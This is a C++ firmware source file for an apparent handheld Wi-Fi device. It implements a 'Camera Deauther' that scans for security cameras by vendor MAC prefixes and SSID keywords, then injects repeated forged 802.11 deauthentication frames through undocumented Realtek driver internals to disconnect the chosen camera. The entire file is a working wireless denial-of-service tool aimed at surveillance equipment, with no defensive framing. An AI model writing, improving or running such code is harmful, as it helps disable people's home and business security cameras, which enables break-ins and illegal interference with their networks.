// ============================================================================
// camera_deauther.cpp — Detect & deauth wireless security cameras
// ============================================================================
#include "app.h"
#include "display.h"
#include "sound.h"
#include "statusbar.h"
#include <WiFi.h>
#include <wifi_conf.h>
#include <wifi_util.h>
#include <wifi_structures.h>
#include <vector>

#define STATUS_BAR_H 14
#define ROW_H 18
#define LIST_Y (STATUS_BAR_H + 14)
#define VISIBLE_ROWS 11
#define LABEL_X 4

// Camera OUI prefixes (manufacturer identification)
typedef struct {
  const char* oui;
  const char* brand;
} CameraOUI;

static const CameraOUI CAMERA_OUIDS[] = {
  {"00:1A:1E", "Ring"},
  {"50:DC:E7", "Ring"},
  {"A0:C9:A0", "Blink"},
  {"00:13:10", "Nest"},
  {"18:B4:30", "Nest"},
  {"1C:BD:B9", "Arlo"},
  {"A4:60:E1", "Wyze"},
  {"00:25:86", "Wyze"},
  {"28:5F:DB", "Reolink"},
  {"C8:F7:42", "Eufy"},
  {"00:0C:E6", "Hikvision"},
  {"54:5A:91", "Hikvision"},
  {"00:25:84", "Dahua"},
  {"AC:37:43", "Dahua"},
  {"00:40:45", "Axis"},
  {"08:00:27", "Generic WiFi"},
  {"F8:1A:67", "Ubiquiti"},
};

#define CAMERA_OUI_COUNT (sizeof(CAMERA_OUIDS) / sizeof(CAMERA_OUIDS[0]))

typedef struct {
  uint8_t bssid[6];
  String ssid;
  String brand;
  int8_t rssi;
  uint8_t channel;
  bool targeted;
} CameraDevice;

static std::vector<CameraDevice> _cameras;
static uint8_t _selected = 0;
static uint8_t _scrollTop = 0;
static bool _scanning = false;
static bool _deauthActive = false;
static unsigned long _lastDeauthTime = 0;
static uint16_t _frameCount = 0;

extern uint8_t* rltk_wlan_info;
extern "C" void* alloc_mgtxmitframe(void* ptr);
extern "C" int dump_mgntframe(void* ptr, void* frame_control);
extern "C" void update_mgntframe_attrib(void* ptr, void* frame_control);

// ── Camera detection ───────────────────────────────────────────────────────
static bool _isCameraDevice(uint8_t* bssid, const char* ssid) {
  char oui[18];
  snprintf(oui, sizeof(oui), "%02X:%02X:%02X", bssid[0], bssid[1], bssid[2]);
  
  for (size_t i = 0; i < CAMERA_OUI_COUNT; i++) {
    if (strcmp(oui, CAMERA_OUIDS[i].oui) == 0) {
      return true;
    }
  }
  
  // SSID heuristics for camera detection
  if (ssid) {
    String s = String(ssid);
    s.toLowerCase();
    if (s.indexOf("camera") >= 0 || s.indexOf("cam") >= 0 ||
        s.indexOf("ring") >= 0 || s.indexOf("wyze") >= 0 ||
        s.indexOf("nest") >= 0 || s.indexOf("arlo") >= 0) {
      return true;
    }
  }
  
  return false;
}

static const char* _getBrandFromOUI(uint8_t* bssid) {
  char oui[18];
  snprintf(oui, sizeof(oui), "%02X:%02X:%02X", bssid[0], bssid[1], bssid[2]);
  
  for (size_t i = 0; i < CAMERA_OUI_COUNT; i++) {
    if (strcmp(oui, CAMERA_OUIDS[i].oui) == 0) {
      return CAMERA_OUIDS[i].brand;
    }
  }
  return "Unknown";
}

// ── Scan callback ─────────────────────────────────────────────────────────
static rtw_result_t _scanHandler(rtw_scan_handler_result_t* scan_result) {
  if (scan_result->scan_complete == 0) {
    rtw_scan_result_t* record = &scan_result->ap_details;
    record->SSID.val[record->SSID.len] = 0;
    
    const char* ssid = (const char*)record->SSID.val;
    uint8_t* mac = (uint8_t*)record->BSSID.octet;
    
    if (_isCameraDevice(mac, ssid)) {
      CameraDevice cam;
      memcpy(cam.bssid, mac, 6);
      cam.ssid = ssid;
      cam.rssi = record->signal_strength;
      cam.channel = record->channel;
      cam.brand = _getBrandFromOUI(mac);
      cam.targeted = false;
      
      _cameras.push_back(cam);
    }
  }
  return RTW_SUCCESS;
}

// ── Deauth frame sender ────────────────────────────────────────────────────
static void _sendDeauthFrame(uint8_t* bssid) {
  typedef struct {
    uint16_t frame_control;
    uint16_t duration;
    uint8_t destination[6];
    uint8_t source[6];
    uint8_t bssid_field[6];
    uint16_t sequence;
    uint16_t reason;
  } DeauthFrame;
  
  DeauthFrame frame;
  frame.frame_control = 0xc0;
  frame.duration = 0xffff;
  memcpy(frame.destination, (uint8_t*)"\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  memcpy(frame.source, bssid, 6);
  memcpy(frame.bssid_field, bssid, 6);
  frame.sequence = 0;
  frame.reason = 0x06;
  
  void* fw = (void*)**(uint32_t**)(rltk_wlan_info + 0x10);
  void* fc = alloc_mgtxmitframe(fw + 0xae0);
  if (fc != 0) {
    update_mgntframe_attrib(fw, fc + 8);
    memset((void*)*(uint32_t*)(fc + 0x80), 0, 0x68);
    uint8_t* fd = (uint8_t*)*(uint32_t*)(fc + 0x80) + 0x28;
    memcpy(fd, &frame, sizeof(DeauthFrame));
    *(uint32_t*)(fc + 0x14) = sizeof(DeauthFrame);
    *(uint32_t*)(fc + 0x18) = sizeof(DeauthFrame);
    dump_mgntframe(fw, fc);
  }
}

// ── Drawing ────────────────────────────────────────────────────────────────
static void _drawList() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_ORANGE);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("Camera Deauther");
  
  if (_scanning) {
    display.setTextColor(COLOR_GREY);
    display.setCursor(100, STATUS_BAR_H + 2);
    display.print("scanning...");
  } else {
    display.setTextColor(COLOR_GREY);
    display.setCursor(100, STATUS_BAR_H + 2);
    char buf[16];
    snprintf(buf, sizeof(buf), "%d found", (int)_cameras.size());
    display.print(buf);
  }
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_GREY);
  
  if (_cameras.size() == 0 && !_scanning) {
    display.setTextColor(COLOR_GREY);
    display.setCursor(50, SCREEN_HEIGHT / 2);
    display.print("No cameras detected");
    return;
  }
  
  uint8_t end = (_scrollTop + VISIBLE_ROWS < (uint8_t)_cameras.size())
                ? _scrollTop + VISIBLE_ROWS
                : (uint8_t)_cameras.size();
  
  for (uint8_t i = _scrollTop; i < end; i++) {
    uint16_t y = LIST_Y + (i - _scrollTop) * ROW_H;
    if (y + ROW_H > SCREEN_HEIGHT) break;
    
    uint16_t bg = (i == _selected) ? COLOR_DARKGREY : COLOR_BLACK;
    tftFillRect(0, y, SCREEN_WIDTH, ROW_H, bg);
    
    display.setTextColor((i == _selected) ? COLOR_CYAN : COLOR_WHITE);
    display.setCursor(LABEL_X, y + 2);
    display.print(_cameras[i].brand);
    display.print(" - ");
    display.print(_cameras[i].ssid.c_str());
    
    display.setTextColor(COLOR_GREEN);
    display.setCursor(LABEL_X, y + 12);
    char buf[20];
    snprintf(buf, sizeof(buf), "CH:%d RSSI:%d", _cameras[i].channel, _cameras[i].rssi);
    display.print(buf);
  }
  
  drawStatusBar();
}

static void _drawAttacking() {
  tftFillRect(0, STATUS_BAR_H, SCREEN_WIDTH, SCREEN_HEIGHT - STATUS_BAR_H, COLOR_BLACK);
  
  display.setTextColor(COLOR_RED);
  display.setTextSize(1);
  display.setCursor(4, STATUS_BAR_H + 2);
  display.print("ATTACKING CAMERA");
  
  tftFillRect(0, STATUS_BAR_H + 12, SCREEN_WIDTH, 1, COLOR_RED);
  
  display.setTextColor(COLOR_WHITE);
  display.setCursor(4, 50);
  display.print(_cameras[_selected].brand);
  display.print(" - ");
  display.print(_cameras[_selected].ssid.c_str());
  
  display.setTextColor(COLOR_GREEN);
  display.setCursor(4, 80);
  char buf[32];
  snprintf(buf, sizeof(buf), "Deauth Frames: %u", _frameCount);
  display.print(buf);
  
  display.setTextColor(COLOR_GREY);
  display.setCursor(4, 210);
  display.print("MID: Stop");
  
  drawStatusBar();
}

// ── App lifecycle ──────────────────────────────────────────────────────────
static void camDeautherEnter() {
  _cameras.clear();
  _selected = 0;
  _scrollTop = 0;
  _deauthActive = false;
  _frameCount = 0;
  
  _scanning = true;
  WiFi.disconnect();
  delay(100);
  wifi_scan_networks(_scanHandler, NULL);
  delay(3000);
  _scanning = false;
  
  _drawList();
}

static void camDeautherUpdate(BtnEvent e) {
  // Handle button events
  if (e != BTN_NONE) {
    if (_deauthActive) {
      if (e == BTN_MID_TAP) {
        _deauthActive = false;
        soundConfirm();
        _drawList();
      }
    }
    else {
      if (e == BTN_UP_TAP && _selected > 0) {
        _selected--;
        if (_selected < _scrollTop) _scrollTop = _selected;
        soundClick();
        _drawList();
      }
      else if (e == BTN_DN_TAP && _selected < (uint8_t)(_cameras.size() - 1)) {
        _selected++;
        if (_selected >= _scrollTop + VISIBLE_ROWS) {
          _scrollTop = _selected - VISIBLE_ROWS + 1;
        }
        soundClick();
        _drawList();
      }
      else if (e == BTN_MID_TAP && _cameras.size() > 0) {
        soundConfirm();
        _deauthActive = true;
        _frameCount = 0;
        _lastDeauthTime = millis();
        wext_set_channel("wlan0", _cameras[_selected].channel);
        _drawAttacking();
      }
    }
  }
  
  // Continuous deauth transmission (moved from cameraDeautherLoop)
  if (!_deauthActive || _cameras.size() == 0) return;
  
  if (millis() - _lastDeauthTime >= 100) {
    _lastDeauthTime = millis();
    
    for (int i = 0; i < 10; i++) {
      _sendDeauthFrame(_cameras[_selected].bssid);
      _frameCount++;
      delay(5);
    }
    
    _drawAttacking();
  }
}

static void camDeautherExit() {
  _deauthActive = false;
  _cameras.clear();
}

extern const App appCameraDeauther = {
  "Camera Deauther",
  camDeautherEnter,
  camDeautherUpdate,
  camDeautherExit
};

void cameraDeautherLoop() {
  if (!_deauthActive || _cameras.size() == 0) return;
  
  if (millis() - _lastDeauthTime >= 100) {
    _lastDeauthTime = millis();
    
    for (int i = 0; i < 10; i++) {
      _sendDeauthFrame(_cameras[_selected].bssid);
      _frameCount++;
      delay(5);
    }
    
    _drawAttacking();
  }
}
